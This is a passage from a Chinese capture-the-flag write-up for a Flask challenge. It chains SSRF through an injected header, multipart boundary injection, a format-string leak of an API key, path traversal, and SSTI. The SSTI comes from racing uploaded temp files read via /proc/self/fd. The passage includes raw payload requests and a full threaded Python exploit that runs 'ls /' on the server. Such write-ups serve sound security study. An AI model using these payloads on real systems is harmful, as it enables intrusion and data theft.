    ip = request.remote_addr
    if ip != '127.0.0.1':
        return 'only localhost', 403

    token = request.headers.get("X-Token", "")
    if token != API_KEY:
        return 'unauth', 403

    file = request.files.get('content')
    content = file.stream.read().decode()

    action = request.files.get("action")
    act = json.loads(action.stream.read().decode())

    if act["type"] == "echo":
        return content, 200
    elif act["type"] == "debug":
        return content.format(app), 200
    else:
        return 'unkown action', 400

@app.route('/heartbeat', methods=['GET', 'POST'])
def heartbeat():
    text = request.values.get('text', "default")
    client = request.values.get('client', "default")
    token = request.values.get('token', "")

    if len(text) > 300:
        return "text too large", 400

    action = json.dumps({"type" : "echo"})

    form_data = {
        'content': ('content', BytesIO(text.encode()), 'text/plain'),
        'action' : ('action', BytesIO(action.encode()), 'text/json')
    }

    headers = {
        "X-Token" : API_KEY,
    }
    headers[client] = token

    response = httpx.post(f"http://{HOST}/action", headers=headers, files=form_data, timeout=10.0)
    if response.status_code == 200:
        return response.text, 200
    else:
        return f'action failed', 500
```

注意到 /action 需要本地访问，且 debug 模式下使用 `content.format(app)`，这里可以打 python 格式化字符串漏洞来泄漏出 API_KEY

所以需要在 /heartbeat 打一个 ssrf 到 /action，注意到这里 `headers[client] = token` 允许我们自定义请求头然后发送 post 请求，可以本地 nc 抓一下正常发送到 /action 的请求为：

```http
POST /action HTTP/1.1
Host: 127.0.0.1:5000
Accept: */*
Accept-Encoding: gzip, deflate
Connection: keep-alive
User-Agent: python-httpx/0.28.1
X-Token: 3cfdaad321617c9df34b8c682df97fe44838a065b8e33dd434af2a309e94b743
AAA: BBB
Content-Length: 320

--0dd69a2236f11ddb1d73140d4d5c0e39
Content-Disposition: form-data; name="content"; filename="content"
Content-Type: text/plain

1
--0dd69a2236f11ddb1d73140d4d5c0e39
Content-Disposition: form-data; name="action"; filename="action"
Content-Type: text/json

{"type": "echo"}
--0dd69a2236f11ddb1d73140d4d5c0e39--
```

那么我们需要注入一个自己的 multipart 包来覆盖 action 参数，通过构造 content 闭合 boundary 即可覆盖，然后 content 参数自身的内容还需要格式化字符串的 payload 来泄漏 API_KEY：

```http
POST /action HTTP/1.1
Host: 127.0.0.1:5000
Accept: */*
Accept-Encoding: gzip, deflate
Connection: keep-alive
User-Agent: python-httpx/0.28.1
X-Token: 3cfdaad321617c9df34b8c682df97fe44838a065b8e33dd434af2a309e94b743
Content-Type: multipart/form-data; boundary=a
Content-Length: 405

--a
Content-Disposition: form-data; name="content"; filename="content"
Content-Type: text/plain

{0.view_functions[admin].__globals__[API_KEY]}
--a
Content-Disposition: form-data; name="action"; filename="a.json"
Content-Type: application/json

{"type": "debug"}
--a--

--a
Content-Disposition: form-data; name="action"; filename="action"
Content-Type: text/json

{"type": "echo"}
--a--
```

![](./images/03.webp)

这样就能设置 Authorization 头访问 admin 了

/admin 处 `os.path.join` 中 tmpl 参数可控明显可以目录穿越读取任意文件

```python
@app.route('/admin', methods=['GET'])
def admin():
    token = request.headers.get("Authorization", "")
    if token != API_KEY:
        return 'unauth', 403

    tmpl = request.values.get('tmpl', 'index.html')
    tmpl_path = os.path.join('./templates', tmpl)

    if not os.path.exists(tmpl_path):
        return 'Not Found', 404

    tmpl_content = open(tmpl_path, 'r').read()
    return render_template_string(tmpl_content), 200
```

但是 flag 的生成方式：

```bash
#!/bin/bash

if [ -n "$FLAG" ]; then
    echo "$FLAG" > "/flag-$(cat /dev/urandom | tr -dc 'a-f0-9' | head -c 32).txt"
    unset FLAG
else
    echo "flag{testflag}" > "/flag-$(cat /dev/urandom | tr -dc 'a-f0-9' | head -c 32).txt"
fi

useradd -M ctf

su ctf -c 'cd /app && python app.py'
```

意味着必须想办法列出目录获取 flag 路径，注意到 render_template_string 此处的 tmpl_content 可以打 ssti，需要找到一个我们能控制内容的文件进行包含，但是 flask 的日志是写在 ByteIO 的，没有文件落地

想起来 p 神之前在 php 中打过[临时文件竞争包含](https://www.leavesongs.com/PENETRATION/docker-php-include-getshell.html)的操作，猜测 flask 中上传文件的数据包也会写入到临时文件中，那么这个临时文件的内容我们只能通过爆破 fd 句柄来得知，也就是需要竞争读取

于是尝试在 /heartbeat 上传大文件，把 ssti payload 放在最前面，然后在 /admin 包含 fd 打 ssti

exp：

```python
import requests
import re
import sys
import threading
import time
import os

# BASE_URL = "http://127.0.0.1:25000"
BASE_URL = "http://223.6.249.127:11350"

def leak_api_key():
    print("[*] Leaking API_KEY...")
    boundary = "a"
    payload = (
        f"{{0.view_functions[admin].__globals__[API_KEY]}}\r\n"
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="action"; filename="a.json"\r\n'
        f"Content-Type: application/json\r\n\r\n"
        f'{{"type": "debug"}}\r\n'
        f"--{boundary}--\r\n")

    if len(payload) > 300:
        print("[-] Payload too long")
        sys.exit(1)

    try:
        r = requests.post(f"{BASE_URL}/heartbeat",
                          data={
                              "text": payload,
                              "client": "Content-Type",
                              "token":
                              f"multipart/form-data; boundary={boundary}"
                          },
                          timeout=5)
    except Exception as e:
        print(f"[-] Leak request failed: {e}")
        # Retry once
        try:
            r = requests.post(f"{BASE_URL}/heartbeat",
                              data={
                                  "text":
                                  payload,
                                  "client":
                                  "Content-Type",
                                  "token":
                                  f"multipart/form-data; boundary={boundary}"
                              },
                              timeout=5)
        except:
            sys.exit(1)

    if r.status_code != 200:
        print(f"[-] Leak failed: {r.status_code}")
        # print(r.text)

    match = re.search(r'([a-f0-9]{64})', r.text)
    if match:
        return match.group(1)

    print("[-] API Key not found")
    # sys.exit(1)
    return None  # For testing without key if needed

def upload_thread(stop_event):
    # Continuously upload large files to /heartbeat.
    # The 'text' param is kept short to pass validation.
    # We add a 'dummy' file field that is large enough to force Werkzeug to write to disk.

    # Payload designed to execute command and reveal flag filename
    ssti_payload = "{{config.__class__.__init__.__globals__['os'].popen('ls /').read()}}"

    # Pad payload to ~1MB to ensure temporary file creation
    padding = "A" * (1024 * 1024 * 2)  # 2MB
    full_content = ssti_payload + padding

    while not stop_event.is_set():
        try:
            # We use a file upload for the padding
            files = {'padding': ('p.txt', full_content, 'text/plain')}
            # 'text' must be provided and short
            data = {'text': 'keepalive'}

            # This request will take some time to upload and process
            requests.post(f"{BASE_URL}/heartbeat",
                          data=data,
                          files=files,
                          timeout=2)
        except Exception:
            # Ignore timeouts or errors, we just want to spam uploads
            pass
        # time.sleep(0.01)

def read_thread(api_key, stop_event, fd_range):
    headers = {"Authorization": api_key}

    while not stop_event.is_set():
        for fd in fd_range:
            if stop_event.is_set(): break
            try:
                # Include /proc/self/fd/X
                r = requests.get(
                    f"{BASE_URL}/admin",
                    params={"tmpl": f"../../../../proc/self/fd/{fd}"},
                    headers=headers,
                    timeout=1)

                if r.status_code == 200:
                    text = r.text
                    # Check for execution evidence (e.g., 'bin', 'etc', 'flag-')
                    if "bin" in text and "etc" in text and "flag-" in text:
                        print(f"\n[+] HIT! Found flag info in fd {fd}")
                        # Extract flag filename from ls output
                        m = re.search(r'(flag-[a-f0-9]+\.txt)', text)
                        if m:
                            print(f"[+] Flag Filename: {m.group(1)}")
                            stop_event.set()

                            # Read the actual flag
                            flag_r = requests.get(
                                f"{BASE_URL}/admin",
                                params={"tmpl": f"../../../../{m.group(1)}"},
                                headers=headers)
                            print(f"[+] FLAG CONTENT: {flag_r.text.strip()}")
                            return
            except Exception:
                pass

if __name__ == "__main__":
    key = leak_api_key()
    if not key:
        print("[-] Could not leak key, exiting.")
        sys.exit(1)

    print(f"[+] API_KEY: {key}")

    stop_event = threading.Event()

    # Start uploader threads to keep temp files on disk
    uploaders = []
    for _ in range(4):  # 4 upload threads
        t = threading.Thread(target=upload_thread, args=(stop_event, ))
        t.start()
        uploaders.append(t)

    # Start reader threads to scan FDs
    readers = []
    # Scan FDs 3 to 30 (Docker/Linux usually assigns low FDs)
    # Split execution across threads

    # Thread 1: 3-10
    t1 = threading.Thread(target=read_thread,
                          args=(key, stop_event, range(3, 11)))
    # Thread 2: 11-20
    t2 = threading.Thread(target=read_thread,
                          args=(key, stop_event, range(11, 21)))
    # Thread 3: 21-30
    t3 = threading.Thread(target=read_thread,
                          args=(key, stop_event, range(21, 31)))
    # Thread 4: 7-8 (Focus on likely candidates strongly)
    t4 = threading.Thread(target=read_thread,
                          args=(key, stop_event, [7, 8, 9]))

    readers.extend([t1, t2, t3, t4])
    for t in readers:
        t.start()

    print("[*] Race condition started. Press Ctrl+C to stop...")

    try:
        while not stop_event.is_set():
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[*] Stopping...")
        stop_event.set()

    for t in uploaders + readers:
        t.join(timeout=1)

    print("[*] Done.")
```

![](./images/04.webp)
